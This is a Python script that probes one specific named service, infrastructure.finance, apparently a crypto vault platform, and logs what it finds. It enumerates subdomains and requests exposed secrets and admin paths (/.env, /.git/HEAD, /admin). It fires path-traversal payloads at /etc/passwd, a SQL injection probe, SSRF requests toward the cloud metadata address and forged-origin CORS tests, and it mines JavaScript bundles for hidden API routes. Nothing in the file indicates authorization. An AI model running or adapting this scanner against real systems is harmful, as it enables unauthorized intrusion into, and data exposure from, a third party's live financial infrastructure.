#!/usr/bin/env python3
import os, re, json, ssl, time, sys, urllib.request, urllib.error, urllib.parse
OUT='/tmp/out'; FILES=OUT+'/files'
os.makedirs(FILES, exist_ok=True)
LOG=open(OUT+'/out.txt','w')
def P(*a):
    s=' '.join(str(x) for x in a)
    print(s); LOG.write(s+'\n'); LOG.flush()
UA='Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/126.0.0.0 Safari/537.36'
def fetch(method, url, headers=None, data=None, timeout=20):
    h={'User-Agent':UA,'Accept':'*/*'}
    if headers: h.update(headers)
    req=urllib.request.Request(url, method=method, headers=h, data=data)
    t0=time.time()
    try:
        r=urllib.request.urlopen(req, timeout=timeout)
        body=r.read(); code=r.status; hd=r.headers
    except urllib.error.HTTPError as e:
        body=e.read(); code=e.code; hd=e.headers
    except Exception as e:
        return None, {}, b'', 'ERR '+repr(e)[:200]
    dt=time.time()-t0
    hs={}
    for k,v in hd.items():
        hs.setdefault(k.lower(),[]).append(v)
    return code, hs, body, 'time=%.2f'%dt
KEEP=('server','content-type','location','x-frame-options','content-security-policy','x-content-type-options','access-control-allow-origin','access-control-allow-credentials','access-control-allow-methods','strict-transport-security','x-powered-by','via','cf-ray','x-vercel-id','cache-control','set-cookie','allow','x-nextjs-cache','age','etag')
def show(name, code, hs, body, note):
    P('---- %s -> code=%s size=%d %s' % (name, code, len(body), note))
    if hs:
        for k in KEEP:
            if k in hs: P('   %s: %s' % (k, ' | '.join(hs[k])[:300]))
    if body:
        txt=body[:1500].decode('utf-8','replace')
        P('   body: '+txt.replace('\n','\\n')[:1500])
    P('')
def save(name, body):
    try: open(os.path.join(FILES,name),'wb').write(body[:400000])
    except Exception: pass
def doh(name, t):
    for base in ('https://cloudflare-dns.com/dns-query','https://dns.google/resolve'):
        try:
            req=urllib.request.Request(base+'?name='+urllib.parse.quote(name)+'&type='+t, headers={'accept':'application/dns-json','User-Agent':UA})
            d=json.load(urllib.request.urlopen(req, timeout=12))
            ans=[a.get('data') for a in d.get('Answer',[])]
            return ans if ans else ('status=%s'%d.get('Status'))
        except Exception as e:
            last='ERR '+repr(e)[:80]
    return last
P('### DAWN PROBE START', time.strftime('%Y-%m-%dT%H:%M:%SZ', time.gmtime()))
P('### DNS (DoH)')
for n in ['infrastructure.finance','api.infrastructure.finance','app.infrastructure.finance','www.infrastructure.finance','manager.infrastructure.finance','admin.infrastructure.finance','staging.infrastructure.finance','dev.infrastructure.finance','docs.infrastructure.finance','status.infrastructure.finance','cdn.infrastructure.finance','beta.infrastructure.finance','test.infrastructure.finance','_dmarc.infrastructure.finance']:
    for t in (['CNAME','A'] if n not in ('infrastructure.finance','_dmarc.infrastructure.finance') else ['A','NS','MX','TXT']):
        P('DNS', n, t, doh(n,t))
P('')
API='https://api.infrastructure.finance'
APP='https://app.infrastructure.finance'
P('### API GET probes')
probes=[('api_root',API+'/'),('api_health',API+'/health'),('api_project',API+'/project'),('api_project_metrics',API+'/project/metrics'),('api_nav',API+'/nav/'),('api_nav_noslash',API+'/nav'),('api_vault_solana_nav',API+'/vault/solana/nav'),('api_robots',API+'/robots.txt'),('api_openapi',API+'/openapi.json'),('api_docs',API+'/docs'),('api_swagger',API+'/swagger-ui'),('api_admin',API+'/admin'),('api_admin_slash',API+'/admin/'),('api_metrics',API+'/metrics'),('api_debug',API+'/debug'),('api_version',API+'/version'),('api_api',API+'/api'),('api_slack',API+'/slack/interactive'),('api_auth',API+'/auth'),('api_login',API+'/login'),('api_env',API+'/.env'),('api_git',API+'/.git/HEAD'),('api_favicon',API+'/favicon.ico'),
 ('api_project_id',API+'/project/1'),('api_project_id0',API+'/project/0'),('api_project_name',API+'/project/dawn'),('api_nav_solana',API+'/nav/solana'),('api_nav_history',API+'/nav/history'),('api_nav_latest',API+'/nav/latest'),('api_vault',API+'/vault'),('api_vault_solana',API+'/vault/solana'),('api_projects',API+'/projects'),('api_user',API+'/user'),('api_users',API+'/users'),('api_status',API+'/status'),('api_info',API+'/info')]
for name,u in probes:
    code,hs,body,note=fetch('GET',u)
    show(name,code,hs,body,note); save('api_'+name+'.body',body)
P('### API path traversal / injection probes')
for name,u in [('trav1',API+'/nav/..%2f..%2f..%2fetc%2fpasswd'),('trav2',API+'/project/..%2f..%2fetc%2fpasswd'),('trav3',API+'/nav/../../../../etc/passwd'),('trav4',API+'/project/%2e%2e%2f%2e%2e%2fetc%2fpasswd'),('trav5',API+'/nav/%252e%252e%252fetc%252fpasswd'),('sqli1',API+'/project?project_id=1%27'),('ssrf1',API+'/project?url=http://169.254.169.254/'),('ssrf2',API+'/nav?url=http://127.0.0.1:8080/health'),('ssrf3',API+'/vault/solana/nav?vault=4rXteUmbxiXvgLqP14eQwtqkLyVNXVCBHnXyLQ9vZkSh'),('xss1',API+'/project/name?callback=alert(1)')]:
    code,hs,body,note=fetch('GET',u)
    show(name,code,hs,body,note); save('api_'+name+'.body',body)
P('### API CORS / OPTIONS / TRACE')
code,hs,body,note=fetch('OPTIONS',API+'/project',{'Origin':'https://evil.example','Access-Control-Request-Method':'GET','Access-Control-Request-Headers':'authorization'})
show('api_options_project',code,hs,body,note)
code,hs,body,note=fetch('GET',API+'/project',{'Origin':'https://evil.example'})
show('api_get_project_evil_origin',code,hs,body,note)
code,hs,body,note=fetch('POST',API+'/project',{'Origin':'https://evil.example','Content-Type':'application/json'},b'{}')
show('api_post_project',code,hs,body,note)
code,hs,body,note=fetch('TRACE',API+'/health')
show('api_trace',code,hs,body,note)
P('### APP GET probes')
app_probes=[('app_root',APP+'/'),('app_robots',APP+'/robots.txt'),('app_sitemap',APP+'/sitemap.xml'),('app_manifest',APP+'/manifest.json'),('app_favicon',APP+'/favicon.ico'),('app_next_buildmanifest',APP+'/_next/static/BUILD_ID_PLACEHOLDER/_buildManifest.js')]
root=None
for name,u in app_probes[:-1]:
    code,hs,body,note=fetch('GET',u)
    show(name,code,hs,body,note); save(name+'.body',body)
    if name=='app_root': root=body
P('### APP HTML asset analysis')
html=(root or b'').decode('utf-8','replace')
P('html_len', len(html))
assets=sorted(set(re.findall(r'/_next/[A-Za-z0-9_./\-]+', html)))
P('assets:', len(assets))
for a in assets[:80]: P('  asset', a)
build=re.findall(r'/\\?_next/static/([A-Za-z0-9_\-]+)/', html)
buildids=sorted(set(build)); P('buildids:', buildids)
for b in (buildids[:2] or ['']):
    if b:
        for p in ['/_next/static/%s/_buildManifest.js'%b,'/_next/static/%s/_ssgManifest.js'%b,'/_next/static/%s/_middlewareManifest.js'%b]:
            code,hs,body,note=fetch('GET',APP+p); show('app_'+p.split('/')[-1], code, hs, body, note); save('app_'+p.split('/')[-1]+'.body', body)
P('### APP JS chunk scan for routes/endpoints')
allassets=assets[:60]
for a in allassets:
    if '/_next/' not in a: continue
    code,hs,body,note=fetch('GET',APP+a)
    if body:
        save('chunk_'+re.sub(r'[^A-Za-z0-9_]','_',a)[-80:]+'.body', body)
        is_maps = '.map' in a
        if not is_maps:
            t=body.decode('utf-8','replace')
            urls=sorted(set(re.findall(r'https?://[A-Za-z0-9._\-]+(?:/[A-Za-z0-9_./\-?=&%]*)?', t)))
            apis=sorted(set(re.findall(r'["\'](/[a-zA-Z0-9_\-]+(?:/[a-zA-Z0-9_\-\[\]\.]+){0,5})["\']', t)))
            srcmap = '.map' in t
            if urls or srcmap:
                P('chunk', a, 'code', code, 'len', len(t), 'sourcemap_ref', srcmap)
                for u in urls[:25]: P('   url', u)
                for x in apis[:40]:
                    if any(k in x.lower() for k in ('api','admin','nav','vault','project','auth','token','graphql','debug','slack')): P('   path', x)
        else:
            P('sourcemap?', a, code, len(body))
P('### APP common routes')
for name,u in [('app_api','/api'),('app_api_health','/api/health'),('app_api_project','/api/project'),('app_api_nav','/api/nav'),('app_api_auth','/api/auth/session'),('app_api_graphql','/api/graphql'),('app_admin','/admin'),('app_manager','/manager'),('app_dashboard','/dashboard'),('app_vault','/vault'),('app_deposit','/deposit'),('app_redeem','/redeem'),('app_points','/points'),('app_sourcemap_test','/server.js.map'),('app_env','/.env'),('app_git','/.git/HEAD')]:
    code,hs,body,note=fetch('GET',APP+u)
    show(name,code,hs,body,note); save(name+'.body',body)
P('### APP CORS')
code,hs,body,note=fetch('OPTIONS',APP+'/',{'Origin':'https://evil.example','Access-Control-Request-Method':'GET'})
show('app_options',code,hs,body,note)
P('### DAWN PROBE DONE')
LOG.close()
